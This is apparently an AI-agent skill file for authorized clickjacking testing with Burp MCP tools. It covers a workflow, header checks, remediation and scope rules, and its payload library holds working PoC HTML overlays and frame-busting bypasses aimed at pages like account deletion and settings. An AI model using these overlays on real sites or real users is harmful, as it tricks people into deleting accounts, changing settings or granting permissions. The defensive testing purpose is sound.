---
skill: clickjacking
name: Clickjacking Testing
version: 1.0.0
category: client-side
severity: medium-high
owasp: [A05:2021]
cwe: [CWE-1021, CWE-693]
tags: [vapt, clickjacking, iframe, ui-redress]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap]
inputs: [target, endpoints, sensitive_actions]
outputs: [findings.json, poc/, evidence/]
---

# Clickjacking

## Purpose
Detect pages that can be framed and whose UI can be overlaid to trick
users into unintended actions — enabling account takeover, state change,
or data exfiltration.

## When to Use
- Any page with state-changing buttons (delete, transfer, send, buy,
  like, follow, share).
- Login/registration pages.
- Account settings (email change, password change, MFA disable).
- Payment / checkout pages.
- OAuth consent screens.
- Admin panels.
- Any endpoint with a one-click action.

## Preconditions & Signals
- Response has no `X-Frame-Options`.
- Response has no `Content-Security-Policy: frame-ancestors`.
- Frame-busting JS is absent or bypassable (`if (top != self)` — bypass
  via `window.location` reset, sandboxed iframe with `allow-scripts` and
  `allow-same-origin` removed, etc.).
- `X-Frame-Options` set to `ALLOW-FROM` (deprecated, browser-dependent).
- `X-Frame-Options` set to `SAMEORIGIN` but subdomain takeover exists.

## Agent Workflow
1. **Enumerate sensitive actions** — login, register, change email,
   change password, delete account, disable MFA, delete resource,
   transfer, buy, admin actions.
2. **Baseline** — send request for each page; capture headers.
3. **Check frame protection**:
   - `X-Frame-Options`: `DENY` (good), `SAMEORIGIN` (partial),
     `ALLOW-FROM` (deprecated), absent (vulnerable)
   - `Content-Security-Policy: frame-ancestors 'none'` (good),
     `'self'` (partial), absent (vulnerable)
4. **Check frame-busting JS** — inspect page for `if (top != self)`,
   `if (top.location != self.location)`, `top.location = self.location`.
   Note: frame-busting JS is bypassable via sandboxed iframe with
   `allow-scripts` only (no `allow-same-origin`), or via
   `window.open` popup-unders.
5. **Confirm exploitability** — craft a PoC HTML page with an iframe
   overlay that tricks the user into clicking an action button.
6. **Assess impact** — what action does the tricked click perform?
   - Account takeover (email change → password reset)
   - Data deletion
   - Payment authorization
   - OAuth permission grant
   - Social media post
7. **Test multi-step clickjacking** — for two-step confirmations,
   use double-click technique or two frames.
8. **Evidence** — PoC HTML, screenshot of overlay, expected vs actual
   outcome.

## Payload Library

**PoC HTML — basic overlay**
```html
<style>
  iframe {
    position: fixed;
    top: 0;
    left: 0;
    width: 100%;
    height: 100%;
    opacity: 0.0001;
    z-index: 9999;
  }
  button {
    position: fixed;
    top: 100px;
    left: 100px;
    z-index: 10000;
  }
</style>
<button>Click to win!</button>
<iframe src="https://target.example/account/delete"></iframe>
```

**PoC HTML — overlay with transparent decoy**
```html
<style>
  iframe {
    position: absolute;
    top: 0;
    left: 0;
    width: 100%;
    height: 100%;
    border: none;
    pointer-events: none;
  }
  .decoy {
    position: absolute;
    top: 100px;
    left: 100px;
    width: 200px;
    height: 50px;
    background: #ccc;
    z-index: 1000;
    pointer-events: auto;
  }
</style>
<div class="decoy">Click to win!</div>
<iframe src="https://target.example/settings"></iframe>
```

**PoC HTML — cursor hijacking (advanced)**
```html
<style>
  iframe { position: fixed; top: 0; left: 0; width: 100%; height: 100%; opacity: 0; }
</style>
<!-- The iframe contains the target button at a known position.
     Attacker overlays their own page and cursor so the user
     clicks the target button thinking they clicked the attacker's button. -->
```

**PoC HTML — drag-and-drop clickjacking**
```html
<style>
  iframe { position: fixed; top: 0; left: 0; width: 100%; height: 100%; opacity: 0; }
</style>
<!-- Attacker uses draggable text to trick user into dragging text into a
     hidden input field. -->
<div draggable="true" ondragstart="event.dataTransfer.setData('text','attacker payload')">
  Drag this text into the box
</div>
<iframe src="https://target.example/settings"></iframe>
```

**PoC HTML — two-step clickjacking**
```html
<iframe src="https://target.example/step1"></iframe>
<iframe src="https://target.example/step2"></iframe>
<!-- User clicks twice, both steps executed. -->
```

**PoC HTML — popup + clickjacking (window.name)**
```html
<script>
window.name = '<html><body>...clickjacked...</body></html>';
window.open('https://target.example/account/delete', '_blank');
</script>
```

**Frame-busting bypass — sandboxed iframe**
```html
<iframe sandbox="allow-scripts" src="https://target.example/account/delete"></iframe>
<!-- allow-scripts only; frame-busting JS may be blocked or bypassed.
     Test both with and without allow-same-origin. -->
```

**Frame-busting bypass — `window.open` popup**
```html
<script>
window.open('https://target.example/account/delete', 'popup', 'width=800,height=600');
// Then overlay popup with clickjacking tricks (limited by browsers).
</script>
```

**Frame-busting bypass — `<object>` / `<embed>` (legacy)**
```html
<object data="https://target.example/account/delete" type="text/html"></object>
```

**Frame-busting bypass — `top.location` resets**
```html
<!-- If target has `if (top != self) top.location = self.location;`,
     bypass by:
     - placing in sandboxed iframe with `allow-scripts` only (top.location
       redirect is blocked)
     - using `window.open` popup with `noopener=no`
     - delaying iframe src -->
```

**Check headers for X-Frame-Options**
```
X-Frame-Options: DENY           (good)
X-Frame-Options: SAMEORIGIN     (partial — vulnerable if subdomain compromised)
X-Frame-Options: ALLOW-FROM https://example.com  (deprecated, inconsistent)
X-Frame-Options: (absent)       (vulnerable)
```

**Check CSP frame-ancestors**
```
Content-Security-Policy: frame-ancestors 'none'           (good)
Content-Security-Policy: frame-ancestors 'self'           (partial)
Content-Security-Policy: frame-ancestors https://trusted.example  (specific)
Content-Security-Policy: (absent)                         (vulnerable)
```

**Check frame-busting JS**
```
if (top != self) top.location = self.location;
if (top.location != self.location) top.location = self.location;
if (parent.frames.length > 0) top.location.replace(self.location);
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| No X-Frame-Options + no CSP frame-ancestors | Vulnerable |
| SAMEORIGIN only + subdomain takeover | Weak |
| Frame-busting JS only (no headers) | Bypassable |
| `frame-ancestors 'none'` present | Not vulnerable |
| `X-Frame-Options: DENY` present | Not vulnerable |
| State-changing button on unframed page | High impact if vulnerable |
| Login page frameable | Clickjacking login (credential theft) |

## False Positives
- Page has `X-Frame-Options: DENY` or `CSP frame-ancestors 'none'`.
- Page has no state-changing actions (info-only).
- Page has frame-busting JS AND no bypass works.
- `SAMEORIGIN` is set and no subdomain takeover (still report as weak).
- Action requires additional confirmation (typed password, MFA,
  re-auth).

## Burp MCP Hooks
- `get_proxy_history` to enumerate pages and their security headers.
- `get_sitemap` to find sensitive actions.
- `send_http1_request` to inspect response headers on each page.
- `set_active_editor_contents` for capturing headers.
- `send_burp_collaborator` for OOB if the clickjacked action triggers
  a callback (email/SMS/notification).

## Reporting
Page, missing protection, sensitive action exposed, PoC HTML,
screenshot, impact (account takeover, data deletion, payment),
CVSS.

## Remediation
- Set `Content-Security-Policy: frame-ancestors 'none'` (modern,
  preferred).
- Set `X-Frame-Options: DENY` (defense-in-depth, legacy).
- Use `frame-ancestors 'self'` if framing by own site is required.
- Add frame-busting JS as defense-in-depth (not sole defense).
- For sensitive actions: require re-authentication, MFA, or a
  CSRF token tied to user intent.
- For OAuth: use `state` parameter + PKCE + consent screen protection.
- Do not use `ALLOW-FROM` (deprecated).
- Consider `SameSite` cookies to reduce impact.

## Safety & Rules
- Authorized scope only.
- Do not host PoC on the target domain.
- Use a test account for impact demonstration.
- Do not trick real users into clicking.
- For OAuth clickjacking, coordinate with the client's identity team.
- Clean up test artifacts.
- Log every request.

## References
- OWASP: "Clickjacking"
- CWE-1021 / CWE-693
- OWASP: "Clickjacking Defense Cheat Sheet"
- PortSwigger: "Clickjacking"